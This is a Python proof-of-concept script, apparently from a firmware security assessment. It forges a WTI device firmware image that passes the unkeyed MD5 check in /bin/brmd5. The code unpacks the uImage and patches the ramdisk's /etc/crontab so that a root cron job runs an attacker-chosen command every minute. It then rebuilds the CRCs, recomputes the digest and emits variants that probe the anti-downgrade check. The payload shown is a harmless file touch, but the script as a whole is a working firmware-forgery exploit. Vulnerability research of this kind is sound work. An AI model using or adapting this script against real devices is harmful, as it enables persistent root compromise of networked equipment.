#!/usr/bin/env python3
"""B09-01 - forge a WTI "MD5 Image File" that /bin/brmd5 accepts.

File layout of the vendor distribution file (reverse engineered from bin/brmd5,
checker @0x8c9c in the v8.13 rootfs):

    [ U-Boot legacy multi-file uImage: 64-byte header + size table + zImage + ramdisk + DTB ]
    "UARTINTEL*******"   16 bytes   \
    "VERSIONLOCK*2309"   16 bytes    |
    "v8.13***********"   16 bytes    |- text records, covered by the digest
    "FLASHW5R0*******"   16 bytes    |
    "FLASH8BIT*******"   16 bytes   /
    MD5( everything before this field )   16 bytes   <- the only integrity check
    "TSM***********1A"   16 bytes   <- unit-type line -> /tmp/unittypeextract.txt

brmd5 truncates the last 32 bytes, hashes the remaining file with MD5 and compares the
result with the 16 bytes stored in the file itself.  There is no key and no signature,
so anyone can produce a valid file for arbitrary content.

Usage: python3 -I forge_md5_image.py <vendor.img> <out_dir> <extracted_/etc/crontab> <crontab_data_block>

The payload change made here: inside the ext2 ramdisk the cron job
    */5 * * * * root /bin/wtinwcon testpipe
in /etc/crontab is replaced (same length, in place) by
    * * * * * root touch /tmp/FORGED_FW; :
i.e. the forged firmware would run an attacker command as root every minute.
<extracted_/etc/crontab> is the read-only copy of /etc/crontab taken from the vendor
image (debugfs rdump).  <crontab_data_block> is the first data block of /etc/crontab
(1024-byte blocks: `debugfs -R "blocks /etc/crontab" ramdisk` -> "(0):197551"); the copy
is compared against that block before anything is changed.  The image also holds an
identical copy of the file and crontab.save / crontab.save~ / crontab~ variants under
other names; they are left untouched.
Outputs: forged.bin, tampered_stale_digest.bin, forged_v6.00.bin, forged_vX.XX.bin,
ramdisk_forged.ext2.gz (for a debugfs check of the modified file).
"""
import gzip, hashlib, struct, sys, zlib
from pathlib import Path

OLD_CRON = b"*/5 * * * * root /bin/wtinwcon testpipe\n"
NEW_CRON = b"* * * * * root touch /tmp/FORGED_FW; :"  # same length; trailing spaces pad if needed
TRAILER_TEXT_LEN = 80  # five 16-byte text records between the uImage and the digest


def md5_image(data: bytes, text: bytes, unit: bytes) -> bytes:
    """Wrap a uImage in the trailer format; the digest is computed by us, the 'attacker'."""
    assert len(text) == TRAILER_TEXT_LEN and len(unit) == 16
    return data + text + hashlib.md5(data + text).digest() + unit


def main():
    fw, out, crontab_path = Path(sys.argv[1]), Path(sys.argv[2]), Path(sys.argv[3])
    out.mkdir(parents=True, exist_ok=True)
    b = fw.read_bytes()
    hdr = bytearray(b[:64])
    magic, hcrc, ts, size, load, ep, dcrc, os_, arch, typ, comp = struct.unpack_from(">7I4B", b, 0)
    assert magic == 0x27051956 and typ == 4, "not a multi-file uImage"
    name = bytes(hdr[32:64])
    end = 64 + size
    sizes, pos = [], 64
    while True:
        n, = struct.unpack_from(">I", b, pos)
        pos += 4
        if not n:
            break
        sizes.append(n)
    comps = [b[pos + sum((n + 3) & ~3 for n in sizes[:i]):][:n] for i, n in enumerate(sizes)]
    text, digest, unit = b[end:end + TRAILER_TEXT_LEN], b[end + TRAILER_TEXT_LEN:end + 96], b[end + 96:]
    print("vendor file      : %d bytes, uImage payload %d bytes, trailer %d bytes" % (len(b), size, len(b) - end))
    print("trailer records  : %s | md5=%s | %s" % (
        b" / ".join(text[i:i + 16] for i in range(0, 80, 16)).decode(), digest.hex(), unit.decode()))
    print("vendor md5 [:-32]: %s  (matches stored digest: %s)" % (hashlib.md5(b[:-32]).hexdigest(),
          hashlib.md5(b[:-32]).digest() == digest))

    # 1. modify the rootfs (ext2 ramdisk) in place, same length, then gzip it again
    ramdisk = bytearray(zlib.decompressobj(31).decompress(comps[1]))
    crontab = crontab_path.read_bytes()
    assert crontab.count(OLD_CRON) == 1
    # data block of /etc/crontab (1024-byte blocks); obtained with
    #   debugfs -R "blocks /etc/crontab" ramdisk      -> (0):197551
    # (the image also holds an identical copy under another name, so the text alone is ambiguous)
    blk = int(sys.argv[4])
    off = blk * 1024
    assert bytes(ramdisk[off:off + len(crontab)]) == crontab, "block %d does not hold /etc/crontab" % blk
    new_cron = NEW_CRON + b" " * (len(OLD_CRON) - 1 - len(NEW_CRON)) + b"\n"
    assert len(new_cron) == len(OLD_CRON)
    ramdisk[off:off + len(crontab)] = crontab.replace(OLD_CRON, new_cron)
    ramdisk2 = bytes(ramdisk)
    gz_ramdisk = gzip.compress(ramdisk2, compresslevel=9, mtime=0)
    back = zlib.decompressobj(31).decompress(gz_ramdisk)
    assert back == ramdisk2 and back[off:off + len(crontab)].count(new_cron) == 1 and len(back) == len(ramdisk)
    print("ramdisk          : %d bytes (gzip %d -> %d), /etc/crontab data block %d (offset %d) patched in place" % (
        len(ramdisk2), len(comps[1]), len(gz_ramdisk), blk, off))
    print("crontab line     : %r -> %r" % (OLD_CRON.rstrip(b"\n"), new_cron.rstrip(b"\n")))

    # 2. rebuild the multi-file uImage (same header fields, new sizes / CRCs)
    new_comps = [comps[0], gz_ramdisk, comps[2]]
    data = struct.pack(">4I", *(len(c) for c in new_comps), 0)
    for c in new_comps:
        data += c + bytes(-len(c) % 4)
    nh = bytearray(hdr)
    struct.pack_into(">I", nh, 4, 0)
    struct.pack_into(">I", nh, 12, len(data))
    struct.pack_into(">I", nh, 24, zlib.crc32(data))
    struct.pack_into(">I", nh, 4, zlib.crc32(bytes(nh)))
    uimage = bytes(nh) + data
    assert zlib.crc32(uimage[:4] + bytes(4) + uimage[8:64]) == struct.unpack_from(">I", uimage, 4)[0]
    print("forged uImage    : payload %d bytes (vendor %d), dcrc 0x%08x -> 0x%08x, image name %r" % (
        len(data), size, dcrc, struct.unpack_from(">I", uimage, 24)[0], name.rstrip(b"\0").decode()))

    # 3. wrap it: recomputed digest (accepted) vs the vendor's stale digest (must be rejected)
    forged = md5_image(uimage, text, unit)
    (out / "forged.bin").write_bytes(forged)
    tampered = uimage + text + digest + unit
    (out / "tampered_stale_digest.bin").write_bytes(tampered)
    assert len(forged) == len(tampered)

    # 4. anti-downgrade probes: older version string, with and without the "vX.XX" bypass record
    assert text[32:48] == b"v8.13***********"
    (out / "forged_v6.00.bin").write_bytes(md5_image(uimage, text[:32] + b"v6.00***********" + text[48:], unit))
    (out / "forged_vX.XX.bin").write_bytes(md5_image(uimage, text[:32] + b"vX.XX***********" + text[48:], unit))
    (out / "ramdisk_forged.ext2.gz").write_bytes(gz_ramdisk)
    for n in ("forged.bin", "tampered_stale_digest.bin", "forged_v6.00.bin", "forged_vX.XX.bin"):
        d = (out / n).read_bytes()
        print("%-27s %d bytes  stored md5=%s  version=%r  md5([:-32]) ok=%s" % (
            n, len(d), d[-32:-16].hex(), d[-80:-64].decode(),
            hashlib.md5(d[:-32]).digest() == d[-32:-16]))


if __name__ == "__main__":
    main()
